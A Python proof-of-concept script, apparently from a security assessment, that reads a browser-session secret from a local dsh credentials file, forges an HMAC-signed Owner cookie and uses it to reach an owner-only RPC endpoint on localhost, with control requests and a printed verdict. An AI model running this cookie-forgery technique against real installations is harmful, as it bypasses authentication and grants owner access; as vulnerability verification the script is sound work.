#!/usr/bin/env python3
"""Path 2: browser-session secret -> forged Owner cookie -> local Owner RPC.

Local, disposable test only. Requires an isolated DSH_HOME, dsh web using that
home, and permissionPresets/catalog as a read-only owner endpoint.

Set DSH_HOME and DSH_PORT (default 13080). Optionally set LAUNCH_TOKEN for a
same-instance legitimate-session control; the token itself is never printed.
"""
import base64
import hashlib
import hmac
import http.cookiejar
import json
import os
import time
import urllib.error
import urllib.request
from pathlib import Path

import yaml

HOME = Path(os.environ["DSH_HOME"])
PORT = int(os.environ.get("DSH_PORT", "13080"))
BASE = f"http://127.0.0.1:{PORT}"
AUTHORITY = f"127.0.0.1:{PORT}"


def b64url(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode("ascii")


def request_json(path: str, body: dict | None = None, cookie: str | None = None):
    data = None if body is None else json.dumps(body).encode()
    req = urllib.request.Request(BASE + path, data=data, method="POST" if body is not None else "GET")
    if data is not None:
        req.add_header("Content-Type", "application/json")
    if cookie is not None:
        req.add_header("Cookie", cookie)
    try:
        with urllib.request.urlopen(req, timeout=10) as response:
            raw = response.read()
            try:
                parsed = json.loads(raw)
                return response.status, parsed
            except json.JSONDecodeError:
                return response.status, raw[:100].decode("utf-8", "replace")
    except urllib.error.HTTPError as error:
        return error.code, error.read(100).decode("utf-8", "replace")


doc = yaml.safe_load((HOME / ".credentials.yaml").read_text())
record = doc["records"]["client-connection/browser-session"]["payload"]
secret_text = record["secret"]
secret = base64.urlsafe_b64decode(secret_text + "=" * (-len(secret_text) % 4))
assert len(secret) == 32

cookie_name = "dsh-auth-" + b64url(hashlib.sha256(AUTHORITY.encode()).digest())


def make_cookie(key: bytes):
    now = int(time.time() * 1000)
    payload = {
        "version": 1,
        "deviceKind": "browser",
        "nonce": b64url(os.urandom(16)),
        "authority": AUTHORITY,
        "issuedAt": now,
        "expiresAt": now + 3600_000,
    }
    body = b64url(json.dumps(payload, separators=(",", ":")).encode())
    signature = b64url(hmac.new(key, body.encode(), hashlib.sha256).digest())
    return f"{cookie_name}=v1.{body}.{signature}"


forged = make_cookie(secret)
bad = make_cookie(os.urandom(32))
message = {
    "type": "client-request",
    "rpcId": "path2-poc",
    "method": "permissionPresets/catalog",
    "payload": {"args": {}},
}

results = {}
results["no_cookie_rpc"] = request_json("/api/permissionPresets/catalog", message)[0]
results["bad_signature_rpc"] = request_json("/api/permissionPresets/catalog", message, bad)[0]
status, envelope = request_json("/api/permissionPresets/catalog", message, forged)
results["forged_cookie_rpc"] = status
value = (envelope.get("result", {}).get("value") if isinstance(envelope, dict) else None) or {}
results["forged_rpc_ok"] = bool(isinstance(envelope, dict) and envelope.get("result", {}).get("ok") is True)
results["forged_default_preset"] = value.get("defaultPreset")
results["forged_options"] = [option.get("value") for option in value.get("options", [])]

if os.environ.get("LAUNCH_TOKEN"):
    jar = http.cookiejar.CookieJar()
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))
    with opener.open(BASE + "/?token=" + os.environ["LAUNCH_TOKEN"], timeout=10) as response:
        results["launch_token_login"] = response.status
    req = urllib.request.Request(
        BASE + "/api/permissionPresets/catalog",
        data=json.dumps(message).encode(),
        method="POST",
        headers={"Content-Type": "application/json"},
    )
    with opener.open(req, timeout=10) as response:
        legit = json.loads(response.read())
    results["legit_cookie_rpc"] = response.status
    results["legit_rpc_ok"] = legit.get("result", {}).get("ok") is True
    legit_value = legit.get("result", {}).get("value", {})
    results["legit_default_preset"] = legit_value.get("defaultPreset")
    results["legit_options"] = [option.get("value") for option in legit_value.get("options", [])]

output = {
    "test": "path2-forge-cookie-rpc",
    "observedAt": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
    "authority": AUTHORITY,
    "secretBytes": len(secret),
    "cookieNameSha256Derived": cookie_name,
    "results": results,
    "verdict": (
        "forged cookie is admitted as an Owner login and reaches the owner-only read RPC"
        if status == 200 and results["forged_rpc_ok"] and results["no_cookie_rpc"] == 401 and results["bad_signature_rpc"] == 401
        else "unexpected result"
    ),
}

if "--summary" in os.sys.argv:
    print(f"no_cookie_rpc={results['no_cookie_rpc']}")
    print(f"bad_signature_rpc={results['bad_signature_rpc']}")
    print(f"forged_cookie_rpc={results['forged_cookie_rpc']}")
    print(f"forged_rpc_ok={results['forged_rpc_ok']}")
    print(f"forged_default_preset={results['forged_default_preset']}")
    print("forged_options=" + ", ".join(str(option) for option in results["forged_options"]))
    print(f"verdict={output['verdict']}")
else:
    print(json.dumps(output, indent=2))
